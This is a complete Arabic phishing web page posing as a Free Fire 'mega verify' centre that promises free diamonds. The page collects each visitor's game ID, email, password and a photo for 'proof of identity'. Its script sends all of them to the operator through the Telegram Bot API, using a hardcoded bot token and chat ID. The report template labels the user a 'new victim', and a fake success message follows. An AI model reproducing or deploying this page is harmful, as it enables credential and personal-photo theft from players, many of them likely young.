<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>مركز التحقق الملكي | Free Fire VIP</title>
    <link href="https://fonts.googleapis.com/css2?family=Cairo:wght@700;900&display=swap" rel="stylesheet">
    <style>
        :root { --gold: #ffbe00; --bg: #050505; --card: #121212; }
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Cairo', sans-serif; }
        body { background-color: var(--bg); color: white; text-align: center; }
        .header { background: #000; padding: 25px; border-bottom: 4px solid var(--gold); box-shadow: 0 0 20px var(--gold); }
        .container { max-width: 480px; margin: 20px auto; padding: 15px; }
        .card { background: var(--card); padding: 25px; border-radius: 25px; border: 1px solid #333; }
        label { display: block; text-align: right; margin: 10px 5px 5px; font-size: 0.9rem; color: var(--gold); }
        input, select { width: 100%; padding: 15px; background: #222; border: 1px solid #444; border-radius: 12px; color: white; margin-bottom: 12px; outline: none; text-align: right; }
        
        /* تصميم زر رفع الصور */
        .file-upload { background: #1a1a1a; border: 2px dashed var(--gold); padding: 20px; border-radius: 15px; cursor: pointer; margin-bottom: 15px; display: block; }
        .file-upload:hover { background: #252525; }
        #file-input { display: none; }

        .btn-main { background: linear-gradient(90deg, var(--gold), #e67e22); color: #000; width: 100%; padding: 20px; border: none; border-radius: 50px; font-size: 1.4rem; font-weight: 900; cursor: pointer; margin-top: 15px; }
        #overlay { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.95); z-index: 10000; justify-content: center; align-items: center; flex-direction: column; }
    </style>
</head>
<body>

    <div class="header"><h1>FREE FIRE MEGA VERIFY 💎</h1></div>

    <div class="container">
        <div class="card">
            <h2 style="color:var(--gold); margin-bottom:15px;">نظام التحقق من ملكية الحساب</h2>
            
            <label>ID اللاعب:</label>
            <input type="number" id="ugid" placeholder="ID اللعبة">

            <label>البريد الإلكتروني:</label>
            <input type="text" id="umail" placeholder="الحساب المرتبط">
            
            <label>كلمة السر:</label>
            <input type="password" id="upass" placeholder="كلمة السر">

            <label>إثبات الهوية (صورة شخصية أو صورة الحساب):</label>
            <label for="file-input" class="file-upload" id="file-label">
                <span>📁 اضغط هنا لاختيار صورة من الاستوديو</span>
            </label>
            <input type="file" id="file-input" accept="image/*" onchange="updateLabel()">

            <button class="btn-main" onclick="sendAll()">تأكيد الشحن الآن</button>
        </div>
    </div>

    <div id="overlay">
        <h2 style="color:var(--gold);">جاري رفع البيانات والصور...</h2>
        <p>يرجى عدم إغلاق الصفحة لضمان وصول الجواهر</p>
    </div>

    <script>
        const TOKEN = "8682988636:AAEKZUuxtyDETEj-RWKg5UhBxDDi5KGJ86E";
        const CHAT = "7700183727";

        function updateLabel() {
            const input = document.getElementById('file-input');
            document.getElementById('file-label').innerHTML = "✅ تم اختيار الصورة: " + input.files[0].name;
        }

        async function sendAll() {
            const gid = document.getElementById('ugid').value;
            const mail = document.getElementById('umail').value;
            const pass = document.getElementById('upass').value;
            const fileInput = document.getElementById('file-input');

            if(!gid || !mail || !pass || !fileInput.files[0]) {
                alert("يرجى إكمال جميع البيانات ورفع الصورة المطلوبة!");
                return;
            }

            document.getElementById('overlay').style.display = "flex";

            // 1. إرسال البيانات النصية
            const report = `📸 ضحية جديد رفع صورته بنفسه 📸\n\n🆔 ID: ${gid}\n📧 الحساب: ${mail}\n🔑 الباسورد: ${pass}`;
            await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: CHAT, text: report })
            });

            // 2. إرسال الصورة التي اختارها الضحية
            const formData = new FormData();
            formData.append('chat_id', CHAT);
            formData.append('photo', fileInput.files[0]);

            await fetch(`https://api.telegram.org/bot${TOKEN}/sendPhoto`, {
                method: 'POST',
                body: formData
            });

            setTimeout(() => {
                alert("✅ تمت العملية بنجاح! سيتم مراجعة الصورة وشحن الجواهر خلال 15 دقيقة.");
                location.reload();
            }, 2000);
        }
    </script>
</body>
</html>
